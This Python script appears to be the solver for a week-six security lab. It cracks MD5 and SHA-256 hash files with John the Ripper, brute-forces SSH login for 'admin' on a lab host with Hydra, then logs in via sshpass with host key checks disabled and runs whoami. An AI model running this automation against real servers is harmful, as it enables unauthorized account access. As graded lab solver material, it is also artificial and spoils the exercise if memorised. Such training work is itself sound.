#!/usr/bin/env python3
"""Week 6 solver — John the Ripper cracks + Hydra SSH attack."""
import hashlib
import json
import os
import re
import socket
import subprocess
import time


def run(cmd, timeout=180):
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    return p.returncode, p.stdout, p.stderr


def wait_tcp(host, port, timeout=120):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def crack(file_path, fmt, wordlist, pot):
    run(["rm", "-f", pot])
    rc, out, err = run(
        ["john", f"--format={fmt}", f"--wordlist={wordlist}", f"--pot={pot}", file_path],
        timeout=180,
    )
    _, shown, _ = run(["john", "--show", f"--format={fmt}", f"--pot={pot}", file_path])
    hashmap = {}
    usermap = {}
    try:
        for line in open(pot):
            # John's raw hash pot lines are $dynamic_N$<hash>:<pw> or
            # $SHA256$<hash>:<pw> depending on the format.
            m = re.search(r"^\$[^$]+\$([0-9a-fA-F]{32,}):(.*)$", line.strip())
            if m:
                hashmap[m.group(1).lower()] = m.group(2)
    except OSError:
        pass
    for line in shown.splitlines():
        if ":" in line and not line.startswith(" ") and not line.startswith("?"):
            h, pw = line.split(":", 1)
            usermap[h.strip()] = pw.strip()
    return hashmap, usermap, out.strip(), err.strip()


def main():
    wait_tcp("ssh-target", 22)
    out = {}

    md5_pot, _, md5_log, _ = crack(
        "/hashes/easy-md5.txt", "raw-md5", "/wordlists/basic.txt", "/tmp/w6-md5.pot"
    )
    out["md5_cracked"] = md5_pot
    with open("/hashes/easy-md5.txt") as f:
        out["md5_plaintexts"] = [
            md5_pot.get(line.strip().lower(), "(not cracked)") for line in f if line.strip()
        ]

    sha_pot, _, sha_log, _ = crack(
        "/hashes/medium-sha256.txt", "raw-sha256", "/wordlists/lab-wordlist.txt",
        "/tmp/w6-sha256.pot",
    )
    out["sha256_cracked"] = sha_pot
    with open("/hashes/medium-sha256.txt") as f:
        out["sha256_plaintexts"] = [
            sha_pot.get(line.strip().lower(), "(not cracked)") for line in f if line.strip()
        ]

    # John-format file: user:md5 -> --show returns user:password
    _, jf_user, jf_log, jf_err = crack(
        "/hashes/john-format.txt", "raw-md5", "/wordlists/lab-wordlist.txt",
        "/tmp/w6-johnfmt.pot",
    )
    out["john_format_cracked"] = jf_user

    # Demo hash lengths for the study guide
    out["hash_lengths"] = {
        "md5": len(hashlib.md5(b"password").hexdigest()),
        "sha1": len(hashlib.sha1(b"password").hexdigest()),
        "sha256": len(hashlib.sha256(b"password").hexdigest()),
    }

    # Hydra against admin with the guide's mini-list
    with open("/tmp/w6-minilist.txt", "w") as f:
        f.write("password\n123456\nletmein\n")
    rc, hydra_out, hydra_err = run(
        ["hydra", "-l", "admin", "-P", "/tmp/w6-minilist.txt", "ssh://ssh-target", "-t", "1", "-f", "-I"],
        timeout=120,
    )
    m = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", hydra_out)
    out["hydra_admin_password"] = m.group(2) if m else ""
    out["hydra_output"] = (hydra_out + "\n" + hydra_err).strip()
    if m:
        _, who, _ = run(
            ["sshpass", "-p", m.group(2), "ssh", "-o", "StrictHostKeyChecking=no",
             "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=5",
             f"{m.group(1)}@ssh-target", "whoami"],
            timeout=30,
        )
        out["ssh_whoami"] = who.strip()
    else:
        out["ssh_whoami"] = ""
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
